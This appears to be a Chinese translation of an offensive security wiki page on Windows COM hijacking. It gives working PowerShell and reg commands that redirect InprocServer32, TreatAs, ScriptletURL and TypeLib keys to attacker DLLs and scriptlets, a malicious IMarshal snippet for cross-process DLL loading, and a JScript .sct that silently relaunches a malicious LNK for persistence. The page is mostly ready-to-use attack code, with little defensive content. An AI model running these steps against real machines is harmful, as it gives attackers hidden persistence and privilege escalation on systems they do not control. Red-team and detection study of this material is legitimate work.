# <span class="translation-source-anchor" id="com-hijacking"></span>COM 劫持

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="searching-non-existent-com-components"></span>搜索不存在的 COM 组件

由于用户可以修改 HKCU 中的值，**COM 劫持**可用作**持久化机制**。使用 `procmon` 可以轻松找到尚不存在、可能由攻击者创建的 COM 注册表项。常用筛选条件：

- **RegOpenKey** 操作。
- 其中 _Result_ 为 **NAME NOT FOUND**。
- 并且 _Path_ 以 **InprocServer32** 结尾。

狩猎时也可使用以下筛选条件变体：

- 还要查找缺失的 **`LocalServer32`** 项。某些 COM 类是进程外服务器，会启动由攻击者控制的 EXE，而不是 DLL。
- 除了 `InprocServer32`，还要搜索涉及 **`TreatAs`** 和 **`ScriptletURL`** 的注册表操作。近期的检测内容和恶意软件分析文章反复提及这些项，因为它们远比常规 COM 注册少见，因此具有很高的指示性。
- 将注册项克隆到 HKCU 时，请从原始位置 `HKLM\Software\Classes\CLSID\{CLSID}\InprocServer32` 复制合法的 **`ThreadingModel`**。使用错误的模型往往会导致激活失败，并使劫持行为更容易被察觉。<sup>[[3]](#references)</sup>
- 在 64 位系统上，同时检查 64 位和 32 位视图（`procmon.exe` 与 `procmon64.exe`、`HKLM\Software\Classes` 和 `HKLM\Software\Classes\WOW6432Node`），因为 32 位应用程序解析到的 COM 注册项可能不同。

确定要冒充哪个不存在的 COM 后，执行以下命令。_如果你决定冒充每隔几秒就会加载一次的 COM，请务必谨慎，这样做可能有些过头。_

```bash
New-Item -Path "HKCU:Software\Classes\CLSID" -Name "{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}"
New-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Name "InprocServer32" -Value "C:\beacon.dll"
New-ItemProperty -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32" -Name "ThreadingModel" -Value "Both"
```

### <span class="translation-source-anchor" id="hijackable-task-scheduler-com-components"></span>可被劫持的任务计划程序 COM 组件

Windows 任务使用自定义触发器调用 COM 对象，而且由于这些对象通过任务计划程序执行，因此更容易预测它们何时会被触发。

<pre class="language-powershell"><code class="lang-powershell"># Show COM CLSIDs
$Tasks = Get-ScheduledTask

foreach ($Task in $Tasks)
{
  if ($Task.Actions.ClassId -ne $null)
  {
    if ($Task.Triggers.Enabled -eq $true)
    {
      $usersSid = "S-1-5-32-545"
      $usersGroup = Get-LocalGroup | Where-Object { $_.SID -eq $usersSid }

      if ($Task.Principal.GroupId -eq $usersGroup)
      {
        Write-Host "Task Name: " $Task.TaskName
        Write-Host "Task Path: " $Task.TaskPath
        Write-Host "CLSID: " $Task.Actions.ClassId
        Write-Host
      }
    }
  }
}

# Sample Output:
<strong># Task Name:  Example
</strong># Task Path:  \Microsoft\Windows\Example\
# CLSID:  {1936ED8A-BD93-3213-E325-F38D112938E1}
# [more like the previous one...]</code></pre>

查看输出后，你可以选择一个例如**每次用户登录时**都会执行的项。

现在，在 **HKEY\CLASSES\ROOT\CLSID** 以及 HKLM 和 HKCU 中搜索 CLSID **{1936ED8A-BD93-3213-E325-F38D112938EF}**，通常会发现 HKCU 中不存在该值。

```bash
# Exists in HKCR\CLSID\
Get-ChildItem -Path "Registry::HKCR\CLSID\{1936ED8A-BD93-3213-E325-F38D112938EF}"

Name           Property
----           --------
InprocServer32 (default)      : C:\Windows\system32\some.dll
               ThreadingModel : Both

# Exists in HKLM
Get-Item -Path "HKLM:Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}" | ft -AutoSize

Name                                   Property
----                                   --------
{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1} (default) : MsCtfMonitor task handler

# Doesn't exist in HKCU
PS C:\> Get-Item -Path "HKCU:Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}"
Get-Item : Cannot find path 'HKCU:\Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}' because it does not exist.
```

然后，你只需创建 HKCU 项；每次用户登录时，你的后门就会运行。

## <span class="translation-source-anchor" id="dangling-com-registrations-and-custom-marshaling"></span>悬空 COM 注册项与自定义封送处理

无需更改注册表，计算机范围的 COM 注册项也可能成为 DLL 植入手段。查找 `InprocServer32` 值，确认其 DLL 文件不存在，并且低权限用户能够创建或修改其最终路径。植入名称完全匹配的 DLL，即可使任何激活该 CLSID 的进程加载攻击者的代码。在 CrossDevice 示例中，注册路径为 `%PROGRAMDATA%\CrossDevice\CrossDevice.Streaming.Source.dll`，因此标准用户可以创建缺失的子目录和 DLL。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="writable-plugin-maps-as-privileged-com-activation-paths"></span>将可写插件映射用作特权 COM 激活路径

可写的插件 ID 到 CLSID 映射表可能让低权限用户选择特权服务要加载的进程内 COM 服务器， 即使无法编辑该类的计算机范围注册项也是如此。<sup>[[8]](#references)[[9]](#references)</sup>在所报告的 Windows 11 `InstallService` 案例中，标准用户可以修改 `StaticPluginMap`；非内置插件 ID 选择了一个 CLSID，随后 `LocalSystem` 服务将该 CLSID 与 `CLSCTX_INPROC_SERVER` 和 `IID_IInstallServicePlugin` 一起传递给 `CoCreateInstance`。<sup>[[8]](#references)[[9]](#references)</sup>已注册的 DLL 会加载到服务进程中，而不是单独的 COM 宿主中。<sup>[[10]](#references)</sup>

相关条件包括对映射具有有效写入权限、可触达的插件请求， 以及低权限用户可控制的 `InprocServer32` DLL 路径。<sup>[[8]](#references)[[9]](#references)</sup>上述 CrossDevice 注册项在报告的案例中提供了路径条件。<sup>[[8]](#references)[[9]](#references)</sup>成功创建的插件对象必须公开所请求的接口，但在 `CoCreateInstance` 完成之前，DLL 就已加载；无法公开该接口本身并不能排除加载期间执行代码的可能。<sup>[[8]](#references)[[11]](#references)</sup>这条服务分派路径不同于下文的自定义 `IMarshal` 路径。有关独立的文件路径原语，请参阅[DLL 劫持](dll-hijacking/)。

### <span class="translation-source-anchor" id="imarshal-as-a-cross-process-dll-load-primitive"></span>`IMarshal`：跨进程 DLL 加载原语

COM 通常使用标准 `OBJREF` 表示接口指针，该对象引用会将接收方指向原始对象。实现 `IMarshal` 的对象则可以生成自定义的 `OBJREF`。其 `GetUnmarshalClass` 方法会提供 CLSID，用于标识在接收进程中重建对象的代码。该 CLSID 无需标识原始对象。COM 会将其解析为进程内服务器，并在分派所请求的接口方法之前加载已注册的 DLL。<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

恶意实现只需在 `GetUnmarshalClass` 中替换为一个悬空 CLSID。<sup>[[5]](#references)</sup>

```c
HRESULT STDMETHODCALLTYPE GetUnmarshalClass(
    REFIID riid, void *pv, DWORD dest_context,
    void *dest_context_ptr, DWORD flags, CLSID *clsid) override
{
    return CLSIDFromString(L"{DANGLING-CLSID}", clsid);
}
```

通过代理方法参数（例如 `[in] IUnknown *`）发送此对象。另一种方式是使用 `CoGetInstanceFromIStorage`，同时让自定义封送的对象实现足够的 `IStorage` 功能，以通过本地检查。远程服务器中的自动解封送会解析被替换的 CLSID，因此 DLL 会在目标方法运行之前加载。<sup>[[5]](#references)</sup>

该原语并不限于缺失的注册项。它还可以强制接收方加载现有的自定义解封送 DLL，并暴露其加载或解封送路径中的错误。<sup>[[5]](#references)</sup>

该攻击链需要满足以下所有条件：<sup>[[5]](#references)</sup>

1. 机器可见的 CLSID 指向缺失或可被替换的进程内 DLL。
2. 攻击者能够将该 DLL 放置到解析出的路径。
3. 存在一个可激活的进程外 COM 服务器，且其运行权限级别符合攻击目标。
4. 该服务器接受自定义封送，并公开一个可通过代理调用、将攻击者对象跨进程边界传递的调用。

### <span class="translation-source-anchor" id="find-dangling-in-process-servers"></span>查找悬空的进程内服务器

[OleViewDotNet](https://github.com/tyranid/oleviewdotnet) 和 [NtObjectManager](https://github.com/googleprojectzero/sandbox-attacksurface-analysis-tools) 可以枚举机器 COM 数据库，并通过常规 Win32 模块解析测试每个服务器。这比使用 `Test-Path` 更合适，因为某些注册项只包含文件名，并依赖加载器搜索路径。<sup>[[5]](#references)</sup>

```powershell
function Test-ComServer($Server) {
    try {
        Use-NtObject ($lib = Import-Win32Module -Path $Server -Flags AsDataFile) { $true }
    } catch { $false }
}

$db = Get-ComDatabase -LoadMode MachineOnly
$classes = Get-ComClass -Database $db -ServerType InProcServer32
$classes | Where-Object { -not (Test-ComServer $_.DefaultServer) } |
    Sort-Object DefaultServer | Select-Object Name, DefaultServer
```

应将结果视为候选列表，而非可利用性的证明。像加载器一样解析路径，然后检查第一个已存在父目录的 DACL，以及目标 DLL（若已存在）的 DACL。只有在攻击者能够创建或替换 COM 实际解析到的路径时，文件缺失才有利用价值。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="select-and-start-a-privileged-receiver"></span>选择并启动一个特权接收器

检查候选 COM 类的 `RunAs`、服务关联、可用接口和 RPC 代理。配置为以 `SYSTEM` 身份运行、但没有命名服务作为后端的类，可能会因 RPCSS 无法启动它而无法直接激活。遇到这种情况时，寻找能够启动其宿主的非特权触发机制，例如可执行的计划任务，并复现用于维持服务器运行的命名事件或 IPC 前置条件。<sup>[[5]](#references)</sup>

例如，易受攻击的 Shell Create Object Handler 链会先创建预期的全局事件，再调用用户可执行的计划任务来启动其宿主。<sup>[[5]](#references)</sup>

```powershell
$ev = New-NtEvent -Win32Path 'Global\ShellCreateObjectTaskReadyEvent' -InitialState $false
Start-ScheduledTask -TaskPath '\Microsoft\Windows\Shell\' -TaskName 'CreateObjectTask'
$ev.Wait()
$object = New-ComObject -Clsid '135fd325-45b7-4c30-89f8-4386961669f0'
```

将生成的对象引用追溯到其宿主，并验证其身份和封送策略。然后枚举接口并将其代理转换为 IDL，以找到诸如 `IUnknown *` 这样的输入参数，用于封送伪造对象。<sup>[[5]](#references)</sup>

```powershell
$objref = Get-ComObjRef -Object $object
Get-ComProcess -ProcessId $objref.ProcessId |
    Select-Object Name, User, CustomMarshalAllowed

Get-ComInterface -Object $object
Get-ComInterface -Name '<interface>' | ConvertTo-ComSourceCode -Parse
```

### <span class="translation-source-anchor" id="custom-marshaling-protections"></span>自定义封送保护

合适的接收器不得拒绝不可信的自定义封送器。两项进程级保护分别是：在传递给 `CoInitializeSecurity` 的功能中设置 `EOAC_NO_CUSTOM_MARSHAL`，以及通过 `IGlobalOptions::Set` 设置 `COMGLB_UNMARSHALING_POLICY_STRONG`。如果有符号信息，可以在 `combase!gCapabilities` 和 `combase!g_GLBOPT_UnmarshalingPolicy` 中检查相应状态；对于其进程解析器支持的 Windows 版本，NtObjectManager 会将结果显示为 `CustomMarshalAllowed`。<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="com-treatas-hijacking--scriptleturl"></span>COM TreatAs 劫持 + ScriptletURL

`TreatAs` 允许一个 CLSID 由另一个 CLSID 模拟。<sup>[[4]](#references)</sup> 从攻击角度来看，这意味着你可以保留原始 CLSID 不变，创建一个指向 `scrobj.dll` 的第二个按用户注册的 CLSID， 然后通过 `HKCU\Software\Classes\CLSID\{Victim}\TreatAs` 将真正的 COM 对象重定向到恶意对象。

以下情况适合采用此方法：

- 目标应用程序在登录时或启动时已经实例化一个稳定的 CLSID
- 你希望仅通过注册表重定向，而不是替换原有的 `InprocServer32`
- 你希望通过 `ScriptletURL` 值执行本地或远程的 `.sct` 脚本小程序

示例工作流程（改编自公开的 Atomic Red Team 攻击技术和较早的 COM 注册表滥用研究）：

```cmd
:: 1. Create a malicious per-user COM class backed by scrobj.dll
reg add "HKCU\Software\Classes\AtomicTest" /ve /t REG_SZ /d "AtomicTest" /f
reg add "HKCU\Software\Classes\AtomicTest\CLSID" /ve /t REG_SZ /d "{00000001-0000-0000-0000-0000FEEDACDC}" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}" /ve /t REG_SZ /d "AtomicTest" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32" /ve /t REG_SZ /d "C:\Windows\System32\scrobj.dll" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32" /v "ThreadingModel" /t REG_SZ /d "Apartment" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ScriptletURL" /ve /t REG_SZ /d "file:///C:/ProgramData/atomic.sct" /f

:: 2. Redirect a high-frequency CLSID to the malicious class
reg add "HKCU\Software\Classes\CLSID\{97D47D56-3777-49FB-8E8F-90D7E30E1A1E}\TreatAs" /ve /t REG_SZ /d "{00000001-0000-0000-0000-0000FEEDACDC}" /f
```

Notes:

- `scrobj.dll` 会读取 `ScriptletURL` 值并执行所引用的 `.sct`，因此你可以将载荷保存在本地文件中，也可以通过 HTTP/HTTPS 从远程获取。
- 当原始 COM 注册在 HKLM 中完整且稳定时，`TreatAs` 尤其方便，因为你只需添加一个简短的按用户重定向，而不必复制整个注册表树。
- 若要在不等待自然触发条件的情况下进行验证，并且目标类支持 STA 激活，你可以使用 `rundll32.exe -sta <ProgID-or-CLSID>` 手动实例化伪造的 ProgID/CLSID。

## <span class="translation-source-anchor" id="com-typelib-hijacking-script-moniker-persistence"></span>COM TypeLib 劫持（脚本：moniker 持久化）

类型库 (TypeLib) 定义 COM 接口，并通过 `LoadTypeLib()` 加载。实例化 COM 服务器时，操作系统还可能通过查询 `HKCR\TypeLib\{LIBID}` 下的注册表项来加载关联的 TypeLib。如果将 TypeLib 路径替换为 **单体对象**，例如 `script:C:\...\evil.sct`，Windows 在解析 TypeLib 时就会执行该脚本小程序，从而实现隐蔽的持久化；当常见组件被访问时便会触发。

已在 Microsoft Web Browser 控件上观察到这种情况（Internet Explorer、嵌入 WebBrowser 的应用程序，甚至 `explorer.exe` 都会频繁加载该控件）。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="steps-powershell"></span>步骤（PowerShell）

1) 找出高频 CLSID 使用的 TypeLib (LIBID)。恶意软件攻击链经常滥用的 CLSID 示例：`{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}`（Microsoft Web Browser）。

```powershell
$clsid = '{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}'
$libid = (Get-ItemProperty -Path "Registry::HKCR\\CLSID\\$clsid\\TypeLib").'(default)'
$ver   = (Get-ChildItem "Registry::HKCR\\TypeLib\\$libid" | Select-Object -First 1).PSChildName
"CLSID=$clsid  LIBID=$libid  VER=$ver"
```

2) 使用 `script:` 单体对象将当前用户的 TypeLib 路径指向本地脚本小程序（无需管理员权限）：

```powershell
$dest = 'C:\\ProgramData\\Udate_Srv.sct'
New-Item -Path "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver\\0\\win32" -Force | Out-Null
Set-ItemProperty -Path "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver\\0\\win32" -Name '(default)' -Value "script:$dest"
```

3) 放置一个精简的 JScript `.sct` 文件，用于重新启动主要载荷（例如初始攻击链使用的 `.lnk`）：

```xml
<?xml version="1.0"?>
<scriptlet>
  <registration progid="UpdateSrv" classid="{F0001111-0000-0000-0000-0000F00D0001}" description="UpdateSrv"/>
  <script language="JScript">
    <![CDATA[
      try {
        var sh = new ActiveXObject('WScript.Shell');
        // Re-launch the malicious LNK for persistence
        var cmd = 'cmd.exe /K set X=1&"C:\\ProgramData\\NDA\\NDA.lnk"';
        sh.Run(cmd, 0, false);
      } catch(e) {}
    ]]>
  </script>
</scriptlet>
```

4) 触发方式——打开 IE、打开嵌入 WebBrowser 控件的应用程序，甚至进行常规的 Explorer 操作，都会加载 TypeLib 并执行脚本小程序，从而在登录或重启时重新启动攻击链。

清理
```powershell
# Remove the per-user TypeLib hijack
Remove-Item -Recurse -Force "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver" 2>$null
# Delete the dropped scriptlet
Remove-Item -Force 'C:\\ProgramData\\Udate_Srv.sct' 2>$null
```

备注
- 同样的方法也可用于其他高频 COM 组件；请务必先从 `HKCR\CLSID\{CLSID}\TypeLib` 中解析出实际的 `LIBID`。
- 在 64 位系统上，还可以填充 `win64` 子项，以供 64 位使用者使用。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [劫持 TypeLib——新的 COM 持久化技术 (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [2] [Check Point Research – ZipLine Campaign：针对美国公司的复杂网络钓鱼攻击](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [重新审视 COM 劫持 (SpecterOps)](https://specterops.io/blog/2025/05/28/revisiting-com-hijacking/)
- [4] [CLSID 键 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/com/clsid-key-hklm)
- [5] [Project Zero - Windows 利用技术：悬空的 COM 对象注册项](https://projectzero.google/2026/09/windows-dangling-com.html)
- [6] [Microsoft Learn - IMarshal 接口](https://learn.microsoft.com/en-us/windows/win32/api/objidl/nn-objidl-imarshal)
- [7] [Microsoft 开放规范 - MS-DCOM OBJREF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dcom/fe6c5e46-adf8-4e34-a8de-3f756c875f31)
- [8] [Dark Elevator 概念验证及技术文章 (califio)](https://github.com/califio/publications/tree/main/MADBugs/windows-CVE-2026-50343)
- [9] [Dark Elevator：Windows 安装服务本地权限提升 (calif.io)](https://blog.calif.io/p/dark-elevator-windows-install-service)
- [10] [CLSCTX 枚举 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/wtypesbase/ne-wtypesbase-clsctx)
- [11] [CoCreateInstance 函数 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance)

{{#include ../../banners/hacktricks-training.md}}

